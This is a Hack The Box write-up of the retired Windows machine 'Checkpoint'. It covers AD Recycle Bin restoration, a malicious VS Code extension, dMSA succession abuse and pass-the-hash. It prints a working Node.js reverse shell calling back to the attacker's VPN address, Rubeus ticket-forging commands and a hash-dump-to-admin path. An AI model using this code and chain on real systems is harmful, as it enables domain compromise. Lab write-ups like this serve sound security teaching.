---
title: "Hack The Box — Checkpoint"
summary: "Restore a deleted AD account, compromise a VS Code extension workflow, abuse dMSA succession, and recover a reused administrator hash from a VMware snapshot."
platform: "Hack The Box"
contentType: "machine"
publicationPolicy: "retired"
difficulty: "Medium"
os: "Windows"
solvedAt: 2026-12-30
publishedAt: 2026-12-30
tags:
  - active-directory
  - ad-recycle-bin
  - vscode-extensions
  - bettersuccessor
  - dmsa
  - kerberos
  - memory-forensics
  - password-reuse
tools:
  - Nmap
  - NetExec
  - bloodyAD
  - smbclient
  - Node.js
  - PowerShell
  - Rubeus
  - Impacket
  - Volatility 3
  - Evil-WinRM
cves: []
htbUrl: "https://app.hackthebox.com/machines/Checkpoint"
cover: "/images/writeups/hackthebox/machines/checkpoint/cover.png"
coverAlt: "Checkpoint machine artwork showing a robed traveller facing a barred purple gate"
featured: false
draft: false
---

> This write-up documents an authorized, retired Hack The Box machine. On 30 December 2026, the official Checkpoint page displayed “Writeups Available,” explained that write-ups unlock after retirement, and offered the official write-up. Flags, tickets, recovered hashes and personal VPN details are omitted. Use values from your own instance.

## Executive summary

Checkpoint starts with a low-privileged domain account that can restore objects from the AD Recycle Bin. Restoring a deleted contractor and testing the supplied password gives write access to a VS Code extension drop zone. An extension placed there executes as `ryan.brooks` through the lab's automated extension workflow. Ryan can create objects in one OU and write a service account's attributes: together, these permissions enable BetterSuccessor, a dMSA succession abuse that grants access to the service account's backup share. A VMware memory snapshot contains a local Administrator hash that is also accepted by the current domain Administrator account. Pass-the-Hash completes the path.

This account follows the observed solve, including the ticket expiry and interrupted-download problems. The supplied machine description already outlined the intended chain; this was an AI-assisted solve with documentation and technical research, not a blind discovery. Search results also exposed community write-up snippets. The successful transitions described here were checked against the session outputs. Sanitized terminal excerpts replace screenshots containing live credential material.

## Target information

| Item | Value |
| --- | --- |
| Target | Checkpoint |
| Platform | Hack The Box |
| Difficulty | Medium |
| Operating system | Windows Server 2025 |
| Domain | `checkpoint.htb` |
| Domain controller | `DC01` / `dc01.checkpoint.htb` |
| Starting account | `alex.turner`; password supplied on the machine page |
| Foothold account | `ryan.brooks` |
| Backup access account | `svc_deploy`, reached through dMSA succession |
| Final authenticated identity | `checkpoint\administrator` |

Commands marked **Kali** run in a local Bash or Zsh terminal. Commands marked **Windows CMD** run in the reverse shell. The final **Evil-WinRM** session is PowerShell. Do not copy prompt prefixes into commands. Replace every uppercase placeholder before execution.

### Prepare the working directory

**Kali:**

```bash
mkdir -p ~/Documents/HackTheBox/Checkpoint/{enum,tickets,tools}
cd ~/Documents/HackTheBox/Checkpoint
export DC='TARGET_IP'
export DOMAIN='checkpoint.htb'
export ADUSER='alex.turner'
export KALI_IP='YOUR_VPN_IP'
read -rs 'ADPASS?Starting password from the HTB machine page: '
export ADPASS
printf '\n'
```

The `read` line above uses Kali's default Zsh syntax. In Bash, use `read -rsp 'Starting password: ' ADPASS` instead. Keep these variables in the terminal used for subsequent Kali commands.

Edit `/etc/hosts` and add a single entry using your current target IP:

```text
TARGET_IP checkpoint.htb dc01.checkpoint.htb dc01
```

Check resolution with `getent hosts dc01.checkpoint.htb`. Kerberos operations below use the hostname even when the network destination is supplied separately as an IP.

## Enumeration

### Identify the domain controller

**Kali:**

```bash
nmap "$DC" -T5 -sV -Pn -p- -oN enum/nmap-all.txt
```

The solve used `-T5`; use a slower scan if your connection drops probes. The relevant results were:

| TCP ports | Service | Significance |
| --- | --- | --- |
| 53 | DNS | Domain infrastructure |
| 88, 464 | Kerberos | Domain authentication |
| 135, 139, 445 | RPC / NetBIOS / SMB | Shares and Windows services |
| 389, 636 | LDAP / LDAPS | Directory enumeration |
| 3268, 3269 | Global Catalog | AD directory services |
| 5985 | WinRM | A possible later remote shell |
| 9389 | AD Web Services | Native AD PowerShell operations |

LDAP identified `checkpoint.htb`; SMB identified `DC01`, Windows Server 2025 build 26100, signing enabled and SMBv1 unavailable. None of those results alone grants elevated access.

### Compare share permissions

```bash
nxc smb "$DC" -d "$DOMAIN" -u "$ADUSER" -p "$ADPASS" \
  --shares | tee enum/alex-shares.txt
```

The starting credentials authenticated successfully:

```text
Share       alex.turner access
DevDrop     READ
NETLOGON    READ
SYSVOL      READ
VMBackups   no listed access
```

`DevDrop` was described as a share for approved `.vsix` packages compatible with VS Code engine `1.118.0`. It was empty when listed:

```bash
smbclient //dc01.checkpoint.htb/DevDrop \
  -U 'alex.turner@checkpoint.htb' -c 'ls'
```

The initial description pointed to Deleted Objects permissions, so the next step was directory enumeration rather than trying to write to a read-only share.

### Enumerate the AD Recycle Bin

```bash
bloodyAD --host "$DC" -d "$DOMAIN" -u "$ADUSER" -p "$ADPASS" \
  get search \
  --base 'CN=Deleted Objects,DC=checkpoint,DC=htb' \
  --filter '(&(isDeleted=TRUE)(objectClass=user))' \
  --attr 'sAMAccountName,distinguishedName,objectGUID,lastKnownParent,msDS-LastKnownRDN,description,userAccountControl,isRecycled' \
  -c 1.2.840.113556.1.4.2064 \
  2>&1 | tee enum/deleted-users.txt
```

The result contained a deleted `mark.davies` account:

```text
distinguishedName: CN=Mark Davies\0ADEL:<OBJECT_GUID>,CN=Deleted Objects,DC=checkpoint,DC=htb
lastKnownParent: OU=Employees,DC=checkpoint,DC=htb
msDS-LastKnownRDN: Mark Davies
sAMAccountName: mark.davies
userAccountControl: NORMAL_ACCOUNT; DONT_EXPIRE_PASSWORD
```

Copy the **complete distinguishedName from your output**, including the `\0ADEL:` portion. `<OBJECT_GUID>` above is a placeholder, not a literal value to pass to the tool.

## Initial access

### Restore the contractor and test password reuse

**Kali:**

```bash
DELETED_DN='PASTE_THE_COMPLETE_DELETED_DISTINGUISHED_NAME'

bloodyAD --host "$DC" -d "$DOMAIN" -u "$ADUSER" -p "$ADPASS" \
  set restore "$DELETED_DN"

bloodyAD --host "$DC" -d "$DOMAIN" -u "$ADUSER" -p "$ADPASS" \
  get object 'mark.davies' \
  --attr 'distinguishedName,sAMAccountName,userAccountControl,memberOf,description'

nxc smb "$DC" -d "$DOMAIN" -u 'mark.davies' -p "$ADPASS" \
  --shares | tee enum/mark-shares.txt
```

The object returned to `CN=Mark Davies,OU=Employees,DC=checkpoint,DC=htb`. The starting password also worked for Mark, and `DevDrop` changed from `READ` to **`READ,WRITE`**. Restoration did not set a new password: the successful login demonstrated reuse of the supplied password.

### Package a VS Code extension

The share's purpose provides the execution route. A VSIX is a packaged extension; its `main` JavaScript module can run when a declared activation event occurs. Here, `onStartupFinished` requests activation after VS Code starts. **Installation and activation are distinct:** the lab's automated workflow eventually activated the extension, but the exact task implementation and interval were not captured during this solve. See the [VS Code activation documentation](https://code.visualstudio.com/api/references/activation-events#onStartupFinished).

**Kali:**

```bash
mkdir -p checkpoint-extension
cd checkpoint-extension
cat > package.json <<'JSON'
{
  "name": "checkpoint-lab",
  "displayName": "Checkpoint Lab",
  "description": "HTB Checkpoint lab extension",
  "version": "0.0.1",
  "publisher": "checkpoint-lab",
  "engines": { "vscode": "^1.118.0" },
  "categories": ["Other"],
  "activationEvents": ["onStartupFinished"],
  "main": "./extension.js"
}
JSON

cat > extension.js <<'JS'
const net = require('net');
const { spawn } = require('child_process');
let socket, shell;

function activate(context) {
  socket = net.createConnection({ host: 'YOUR_VPN_IP', port: 4444 });
  socket.on('connect', () => {
    shell = spawn('cmd.exe', ['/Q'], { stdio: ['pipe', 'pipe', 'pipe'] });
    socket.pipe(shell.stdin);
    shell.stdout.pipe(socket, { end: false });
    shell.stderr.pipe(socket, { end: false });
    shell.on('error', () => socket.destroy());
    shell.on('exit', () => socket.end());
    shell.stdin.on('error', () => socket.destroy());
  });
  socket.on('error', () => { if (shell) shell.kill(); });
  socket.on('close', () => { if (shell) shell.kill(); });
  context.subscriptions.push({ dispose: deactivate });
}

function deactivate() {
  if (socket) socket.destroy();
  if (shell) shell.kill();
}

module.exports = { activate, deactivate };
JS
```

Replace `YOUR_VPN_IP` inside `extension.js` with your own VPN address; the quoted heredoc intentionally does not expand shell variables. Then package it:

```bash
node --check extension.js
npx --yes --package @vscode/vsce vsce package \
  --allow-missing-repository --skip-license --no-dependencies \
  --out checkpoint-lab-0.0.1.vsix
```

Start the listener in a second Kali terminal **before** uploading:

```bash
rlwrap nc -lvnp 4444
```

From the extension directory, upload using Mark's restored account and enter the reused starting password when prompted:

```bash
smbclient //dc01.checkpoint.htb/DevDrop \
  -U 'mark.davies@checkpoint.htb' \
  -c 'put checkpoint-lab-0.0.1.vsix; ls'
```

Wait for the lab workflow. Once the callback arrives, verify the identity rather than assuming it is the account used to upload:

**Windows CMD:**

```cmd
whoami
hostname
whoami /groups
whoami /priv
```

```text
checkpoint\ryan.brooks
DC01
```

Ryan belonged to `DevTeam` and `VPN-Users`. The shell had medium integrity, and the listed token privileges did not provide an immediate local administrator route.

```cmd
type "%USERPROFILE%\Desktop\user.txt"
```

Record your own user flag. Its value is intentionally omitted here.

## Privilege escalation

### Inspect Ryan's directory permissions

In the reverse shell, run each PowerShell command as a single line. This preserves the existing CMD shell while loading the Active Directory module:

```cmd
powershell -NoProfile -Command "Import-Module ActiveDirectory; Get-ADOrganizationalUnit -Filter * | Select-Object Name,DistinguishedName; Get-ADUser -Filter * -Properties Description | Select-Object SamAccountName,DistinguishedName,Description"
```

The relevant objects were `OU=DMSAHolder` and the deployment account `svc_deploy`. Read their security descriptors:

```cmd
powershell -NoProfile -Command "Import-Module ActiveDirectory; $o=Get-ADObject -Identity 'OU=DMSAHolder,DC=checkpoint,DC=htb' -Properties nTSecurityDescriptor; $o.nTSecurityDescriptor.Access | Where-Object { $_.IdentityReference -match '\\(ryan\.brooks|DevTeam|VPN-Users)$' } | Format-List IdentityReference,AccessControlType,ActiveDirectoryRights,ObjectType,InheritanceType,IsInherited"

powershell -NoProfile -Command "Import-Module ActiveDirectory; $o=Get-ADObject -Identity 'CN=svc_deploy,OU=ServiceAccounts,DC=checkpoint,DC=htb' -Properties nTSecurityDescriptor; $o.nTSecurityDescriptor.Access | Where-Object { $_.IdentityReference -match '\\(ryan\.brooks|DevTeam|VPN-Users)$' } | Format-List IdentityReference,AccessControlType,ActiveDirectoryRights,ObjectType,InheritanceType,IsInherited"
```

| Object | Principal | Confirmed permission |
| --- | --- | --- |
| `OU=DMSAHolder,DC=checkpoint,DC=htb` | `CHECKPOINT\ryan.brooks` | Allow `CreateChild`, unrestricted object type |
| `CN=svc_deploy,OU=ServiceAccounts,DC=checkpoint,DC=htb` | `CHECKPOINT\ryan.brooks` | Allow `GenericWrite` |

An independent LDAP read from Kali also showed why `svc_deploy` mattered:

```bash
bloodyAD --host "$DC" -d "$DOMAIN" -u "$ADUSER" -p "$ADPASS" \
  get object 'CN=svc_deploy,OU=ServiceAccounts,DC=checkpoint,DC=htb' \
  --attr 'distinguishedName,userAccountControl,memberOf,description'
```

```text
memberOf: CN=BackupAccess,OU=ServiceAccounts,DC=checkpoint,DC=htb;
          CN=Remote Management Users,CN=Builtin,DC=checkpoint,DC=htb
description: Deployment service account
```

### Establish the dMSA succession relationship

Delegated Managed Service Accounts support migration from a legacy service account. BetterSuccessor abuses the directory permissions needed to establish that relationship. In this lab, Ryan could create a dMSA and write the corresponding succession attributes on `svc_deploy`. Both sides of the link matter for this post-patch path; `CreateChild` alone is not the complete prerequisite. The underlying issue is excessive directory authorization, not a broken encryption algorithm. See [Altered Security's BetterSuccessor research](https://www.alteredsecurity.com/post/bettersuccessor-still-abusing-dmsa-for-privilege-escalation-badsuccessor-after-patch).

First preserve the values returned before changing the service account. In an engagement, validate that the backup read is complete before relying on it for restoration.

**Windows CMD:**

```cmd
powershell -NoProfile -Command "Import-Module ActiveDirectory; Get-ADObject -Identity 'CN=svc_deploy,OU=ServiceAccounts,DC=checkpoint,DC=htb' -Properties msDS-SupersededManagedAccountLink,msDS-SupersededServiceAccountState | Export-Clixml -LiteralPath ($env:TEMP+'\svc-deploy-before.xml')"
```

Create the dMSA with Ryan authorized to retrieve its managed password and identify the predecessor:

```cmd
powershell -NoProfile -Command "Import-Module ActiveDirectory; New-ADServiceAccount -Name 'checkpoint_dmsa' -DNSHostName 'checkpoint-dmsa.checkpoint.htb' -CreateDelegatedServiceAccount -Path 'OU=DMSAHolder,DC=checkpoint,DC=htb' -PrincipalsAllowedToRetrieveManagedPassword 'ryan.brooks' -KerberosEncryptionType AES256 -OtherAttributes @{'msDS-ManagedAccountPrecededByLink'='CN=svc_deploy,OU=ServiceAccounts,DC=checkpoint,DC=htb';'msDS-DelegatedMSAState'=2} -PassThru"
```

Expected account name: `checkpoint_dmsa$`. Configure the legacy account's link back to the new dMSA:

```cmd
powershell -NoProfile -Command "Import-Module ActiveDirectory; Set-ADObject -Identity 'CN=svc_deploy,OU=ServiceAccounts,DC=checkpoint,DC=htb' -Replace @{'msDS-SupersededManagedAccountLink'='CN=checkpoint_dmsa,OU=DMSAHolder,DC=checkpoint,DC=htb';'msDS-SupersededServiceAccountState'=2}"
```

If the dMSA already exists from a previous attempt, inspect that object instead of repeatedly running `New-ADServiceAccount`. Verify the relationship through LDAP from Kali:

```bash
bloodyAD --host "$DC" -d "$DOMAIN" -u "$ADUSER" -p "$ADPASS" \
  get object 'CN=checkpoint_dmsa,OU=DMSAHolder,DC=checkpoint,DC=htb' \
  --attr 'sAMAccountName,msDS-ManagedAccountPrecededByLink,msDS-DelegatedMSAState'

bloodyAD --host "$DC" -d "$DOMAIN" -u "$ADUSER" -p "$ADPASS" \
  get object 'CN=svc_deploy,OU=ServiceAccounts,DC=checkpoint,DC=htb' \
  --attr 'memberOf,msDS-SupersededManagedAccountLink,msDS-SupersededServiceAccountState'
```

The new account pointed to `svc_deploy` with state `2`, and `svc_deploy` pointed back to the dMSA with state `2`. During the solve, PowerShell and ADSI reads of the service account appeared blank while this independent LDAP read showed the successful update. The cause was not established; an empty display was not sufficient evidence that the write had failed.

### Obtain and retain the original Ryan TGT

Use a Rubeus build that supports `asktgs /dmsa`; the observed version was `2.3.3`. The [official project](https://github.com/GhostPack/Rubeus) provides source and usage documentation. This solve used a third-party SharpCollection build, which should not be confused with an official GhostPack binary release.

For source builds, follow the official project's compilation instructions. The binary used during this solve was obtained from [SharpCollection's .NET 4.7 AnyCPU Rubeus build](https://github.com/Flangvik/SharpCollection/blob/master/NetFramework_4.7_Any/Rubeus.exe). That branch can change, so verify `/dmsa` support rather than assuming every file with the same name is equivalent.

Place your selected `Rubeus.exe` in the Kali `tools` directory and serve it:

```bash
cd ~/Documents/HackTheBox/Checkpoint
python3 -m http.server 8000 --bind "$KALI_IP" --directory tools
```

**Windows CMD**, substituting your VPN address:

```cmd
cd /d "%TEMP%"
powershell -NoProfile -Command "Invoke-WebRequest -UseBasicParsing -Uri 'http://YOUR_VPN_IP:8000/Rubeus.exe' -OutFile 'Rubeus.exe'"
Rubeus.exe /? | findstr /i dmsa
Rubeus.exe tgtdeleg /target:HOST/dc01.checkpoint.htb /nowrap
```

Save the returned original Ryan TGT Base64 locally. It is a credential: do not publish it. It is the input named `RYAN_TGT_BASE64` below. Retain the **original Ryan TGT**, not just the later dMSA or CIFS tickets.

### Request a dMSA ticket, then a CIFS ticket

**Windows CMD:**

```cmd
Rubeus.exe asktgs /targetuser:checkpoint_dmsa$ /service:krbtgt/CHECKPOINT.HTB /dc:dc01.checkpoint.htb /dmsa /opsec /ticket:RYAN_TGT_BASE64 /outfile:checkpoint-dmsa-01.kirbi /nowrap

Rubeus.exe asktgs /ticket:checkpoint-dmsa-01.kirbi /service:cifs/dc01.checkpoint.htb /dc:dc01.checkpoint.htb /outfile:checkpoint-cifs-01.kirbi /nowrap
```

Both requests should report success. The second output should identify `cifs/dc01.checkpoint.htb` and `checkpoint_dmsa$`. A successful ticket request is not yet proof that the desired share is accessible; test the share next.

**Use a new output filename on every refresh.** This Rubeus build refused to overwrite an existing `.kirbi`. A successful request followed by “already exists! Data not written to file” leaves the old file in place. For a second attempt, use `-02` in both filenames and pass the new dMSA filename to the CIFS request.

Copy only the Base64 payload of the **CIFS** ticket into `tickets/checkpoint-cifs.b64` on Kali, then convert it:

```bash
cd ~/Documents/HackTheBox/Checkpoint
nano tickets/checkpoint-cifs.b64
tr -d '[:space:]' < tickets/checkpoint-cifs.b64 \
  | base64 -d > tickets/checkpoint-cifs.kirbi
impacket-ticketConverter \
  tickets/checkpoint-cifs.kirbi tickets/checkpoint-cifs.ccache
chmod 600 tickets/checkpoint-cifs.*
```

Do not include Rubeus banners, labels or the separately printed session key in the Base64 file.

### Open the backup share from Kali

```bash
KRB5CCNAME="$PWD/tickets/checkpoint-cifs.ccache" impacket-smbclient \
  -k -no-pass -dc-ip "$DC" -target-ip "$DC" \
  'checkpoint.htb/checkpoint_dmsa$@dc01.checkpoint.htb'
```

At the **Impacket SMB prompt**, run:

```text
use VMBackups
ls
cd NightlyBackup_2024-11-01
cd memory forensics
ls
```

This is a file-transfer prompt, not a Windows shell: `whoami` is not a valid command there. The listing exposed a VMware snapshot of a Windows Server 2019 machine:

| File | Size observed |
| --- | ---: |
| `Windows Server 2019-Snapshot1.vmem` | 2,147,483,648 bytes |
| `Windows Server 2019-Snapshot1.vmsn` | 138,164,859 bytes |
| `Windows Server 2019.vmdk` | About 10 GB |

The memory and snapshot metadata files were sufficient for the observed memory analysis; the full virtual disk was not downloaded.

### Download the snapshot and handle short ticket lifetimes

Set the local destination to your actual working directory in the SMB client:

```text
lcd /home/kali/Documents/HackTheBox/Checkpoint
get Windows Server 2019-Snapshot1.vmsn
get Windows Server 2019-Snapshot1.vmem
```

In the tested Impacket client, `get` and `cd` accept the remaining line as the path, including spaces. The commands above intentionally omit quotes.

The `.vmsn` download completed, but the memory download hit:

```text
STATUS_NETWORK_SESSION_EXPIRED
The client session has expired, so the client must re-authenticate
to continue accessing the remote resources.
```

The dMSA-derived tickets in this run were short-lived, around 15 minutes. A 2 GiB transfer exceeded the available window. A retry that starts from zero can hit the same problem again.

Generate a fresh dMSA ticket using the still-valid **original Ryan TGT**, request a fresh CIFS ticket, and repeat the Base64 conversion to replace the Kali cache. The original Ryan TGT lasted much longer in this run. Check the actual start/end times printed by Rubeus rather than assuming the same lifetime on another instance. If the original TGT is no longer valid, this reuse path is unavailable.

A later `tgtdeleg` call returned `InitializeSecurityContext error: -2146893042`, corresponding to `SEC_E_NO_CREDENTIALS`. That did not invalidate the original TGT already saved. Reusing the saved, unexpired ticket avoided depending on a new `tgtdeleg` request from the changed session.

Use the following local helper to preserve completed bytes between SMB sessions. It uses Impacket's `getFile(..., offset=...)` support, performs no ticket renewal itself, and assumes the remote snapshot remains unchanged.

**Kali**, from the Checkpoint directory:

```bash
cat > download-memory.py <<'PY'
import os
import time
from pathlib import Path
from impacket.smbconnection import SMBConnection

dc = os.environ["DC"]
local = Path("Windows Server 2019-Snapshot1.vmem")
remote = r"NightlyBackup_2024-11-01\memory forensics\Windows Server 2019-Snapshot1.vmem"
expected = 2147483648
offset = local.stat().st_size if local.exists() else 0
cache = Path("tickets/checkpoint-cifs.ccache").resolve()

if offset == expected:
    print("The local file already has the expected size.")
    raise SystemExit(0)
if offset > expected:
    raise SystemExit("Local file is larger than expected; inspect it first.")
if not cache.is_file():
    raise SystemExit("Missing CIFS credential cache.")

os.environ["KRB5CCNAME"] = str(cache)
done = offset
last = time.monotonic()
connection = None
try:
    connection = SMBConnection("dc01.checkpoint.htb", dc, timeout=120)
    connection.kerberosLogin(
        "checkpoint_dmsa$", "", "checkpoint.htb", kdcHost=dc
    )
    print(f"Connected; resuming at {offset:,} bytes.", flush=True)
    with local.open("ab") as output:
        def save(data):
            global done, last
            output.write(data)
            done += len(data)
            if time.monotonic() - last >= 2:
                print(
                    f"{done / expected:6.1%} - "
                    f"{done / 1048576:.1f} / 2048 MiB",
                    end="\r", flush=True
                )
                last = time.monotonic()
        connection.getFile("VMBackups", remote, save, offset=offset)
    actual = local.stat().st_size
    print(f"\nSaved {actual:,} bytes.")
    if actual != expected:
        raise RuntimeError("The download is still incomplete.")
except Exception as error:
    print(f"\nError: {error}")
    print("Partial file preserved. Refresh the cache and run again.")
    raise SystemExit(1)
finally:
    if connection is not None:
        try:
            connection.close()
        except Exception:
            pass
PY

python3 download-memory.py
```

Use a Python environment containing Impacket. If `python3` cannot import it, create a dedicated venv and install `impacket==0.13.1`, the version observed in this solve, then run the helper with that venv's Python.

After a session expiry, refresh the cache and run the same helper again without deleting the partial `.vmem`. The first preserved segment in this solve was about 1,094 MiB; the next transfer continued from that point.

Check both lengths:

```bash
stat -c '%n: %s bytes' \
  'Windows Server 2019-Snapshot1.vmem' \
  'Windows Server 2019-Snapshot1.vmsn'
```

```text
Windows Server 2019-Snapshot1.vmem: 2147483648 bytes
Windows Server 2019-Snapshot1.vmsn: 138164859 bytes
```

Matching lengths establish completeness against the listing, not cryptographic integrity. Keep the matching `.vmem` and `.vmsn` together with their original base names.

### Analyze the memory image

**Kali:**

```bash
python3 -m venv tools/vol3-venv
tools/vol3-venv/bin/python -m pip install 'volatility3==2.28.2' pycryptodome

tools/vol3-venv/bin/vol \
  -f 'Windows Server 2019-Snapshot1.vmem' \
  windows.info 2>&1 | tee enum/memory-info.txt
```

The first run downloaded and processed Windows symbols. It identified a 64-bit Windows image with build `17763`, consistent with the older server snapshot. This is separate from the live Server 2025 domain controller.

Extract local account hashes from the registry data present in memory:

```bash
tools/vol3-venv/bin/vol \
  -f 'Windows Server 2019-Snapshot1.vmem' \
  windows.registry.hashdump \
  2>&1 | tee enum/memory-hashes.txt
```

Sanitized result:

```text
User              rid   lmhash       nthash
Administrator     500   [REDACTED]   [ADMINISTRATOR_NT_HASH]
Guest             501   [REDACTED]   [REDACTED]
DefaultAccount    503   [REDACTED]   [REDACTED]
WDAGUtilityAccount 504   [REDACTED]   [REDACTED]
```

Use the `nthash` column from the `Administrator` row, not the LM column. These are local accounts from the old snapshot. Their presence does **not** by itself prove domain access; the next authentication test establishes reuse. The plugin is documented in [Volatility's hashdump reference](https://volatility3.readthedocs.io/en/latest/volatility3.plugins.windows.registry.hashdump.html).

### Validate reuse and read the root flag

**Kali:**

```bash
ADMIN_NT='ADMINISTRATOR_NT_HASH_FROM_YOUR_OUTPUT'
nxc smb "$DC" -d "$DOMAIN" -u Administrator -H "$ADMIN_NT"
```

The test authenticated as `checkpoint.htb\Administrator` and returned `(Pwn3d!)`. This confirmed that the recovered credential was accepted by the live domain account. No password cracking was needed.

```bash
evil-winrm -i "$DC" -u Administrator -H "$ADMIN_NT"
```

**Evil-WinRM PowerShell:**

```powershell
whoami
hostname
Get-ChildItem -LiteralPath 'C:\Users' -Directory
Get-ChildItem -LiteralPath 'C:\Users\max.palmer\Desktop' -Force
Get-Content -LiteralPath 'C:\Users\max.palmer\Desktop\root.txt'
```

The authenticated identity was `checkpoint\administrator` on `DC01`. The root flag was in **Max Palmer's Desktop**, not `C:\Users\Administrator\Desktop`. Its value is omitted. Authentication identity and flag location are separate facts: the profile directory containing a flag does not determine the current shell user.

## What did not work

| Observation | Response and conclusion |
| --- | --- |
| `bloodyAD: bad interpreter ... python: no such file or directory` | The pipx environment was broken. `pipx reinstall bloodyad --python /usr/bin/python3`, then `rehash` in Zsh, repaired the entry point. This was a local tooling failure. |
| `Get-Acl` against an `AD:` provider path failed | Reading `nTSecurityDescriptor` through `Get-ADObject` exposed the relevant ACLs. |
| Local reads displayed blank succession attributes | An independent authenticated LDAP read confirmed the values. The discrepancy was observed but not definitively explained. |
| `net user svc_deploy /domain` returned access denied | It did not prevent authenticated LDAP enumeration of that account. |
| CIFS ticket import succeeded, but Windows `dir` returned access denied | Using the exported ticket through Impacket on Kali reached `VMBackups`. The local session's exact failure cause was not established. |
| Rubeus refused to overwrite an existing output file | Unique filenames prevented accidentally using a stale ticket after a successful refresh. |
| `smbget` returned `smbc_open: Invalid argument` | It did not provide a working resume path in this environment. The tested route used Impacket with an explicit offset. |
| The 2 GiB memory transfer outlived its SMB session | Preserve partial bytes, refresh the CIFS cache, reconnect and resume. |
| `tgtdeleg` later returned `SEC_E_NO_CREDENTIALS` | The original, still-valid Ryan TGT remained usable for the next dMSA request. |
| Administrator's Desktop did not contain `root.txt` | Enumerate the actual user directories; the observed location was `max.palmer\Desktop`. |

## Attack path

1. Authenticate as the supplied low-privileged `alex.turner` account.
2. Discover and restore the deleted `mark.davies` account from AD Recycle Bin.
3. Confirm password reuse and Mark's write access to `DevDrop`.
4. Upload a VSIX; the extension workflow produces a shell as `ryan.brooks` and access to the user flag.
5. Identify Ryan's `CreateChild` permission over `DMSAHolder` and `GenericWrite` over `svc_deploy`.
6. Configure both sides of a dMSA succession relationship and obtain a CIFS ticket.
7. Reach `VMBackups` and download the VMware memory snapshot, resuming after ticket expiry.
8. Recover the old local Administrator NT hash and confirm it is reused by the live domain Administrator.
9. Authenticate through WinRM and read the root flag from `C:\Users\max.palmer\Desktop`.

## Lessons learned

- **Account restoration is a security boundary.** Deleted objects can retain useful identity data and access relationships. Restrict restoration rights and reset credentials before returning old accounts to service.
- **A writable software drop zone can become code execution.** Separate package submission from approval and deployment. Verify package provenance and run deployment workflows with narrowly scoped privileges.
- **AD permissions compose.** The relevant path required both object creation and write access to the account being superseded. Review dMSA creation permissions alongside legacy account ACLs and monitor migration-link changes.
- **Credential backups remain credentials.** Memory snapshots can retain account material long after the original server is decommissioned. Restrict and protect backups, and keep local administrator passwords distinct from domain credentials.
- **Validate each transition.** Successful object modification, ticket issuance, share access and domain authentication are different checkpoints. Check their outputs separately.
- **Preserve useful state during troubleshooting.** Retaining the original TGT and partial download avoided repeating the entire chain. Track filenames, ticket end times and exact byte counts.

The commands above changed directory objects and placed a lab extension on a share. For a fresh repeat of this dedicated HTB instance, a machine reset provides a clean baseline. In a real engagement, document the created artifacts and restore verified original state under the agreed cleanup process; the saved XML alone is not proof that cleanup occurred.

## References

- [Hack The Box — Checkpoint](https://app.hackthebox.com/machines/Checkpoint)
- [bloodyAD user guide](https://github.com/CravateRouge/bloodyAD/wiki/User-Guide)
- [AD Recycle Bin exploration](https://cravaterouge.com/articles/ad-bin/)
- [VS Code extension activation events](https://code.visualstudio.com/api/references/activation-events)
- [VS Code extension packaging](https://code.visualstudio.com/api/working-with-extensions/publishing-extension)
- [BetterSuccessor research — Altered Security](https://www.alteredsecurity.com/post/bettersuccessor-still-abusing-dmsa-for-privilege-escalation-badsuccessor-after-patch)
- [GhostPack Rubeus](https://github.com/GhostPack/Rubeus)
- [Impacket ticket converter](https://github.com/fortra/impacket/blob/master/examples/ticketConverter.py)
- [Impacket SMB connection API](https://github.com/fortra/impacket/blob/master/impacket/smbconnection.py)
- [Volatility 3 registry hashdump](https://volatility3.readthedocs.io/en/latest/volatility3.plugins.windows.registry.hashdump.html)
- [Evil-WinRM](https://github.com/Hackplayers/evil-winrm)
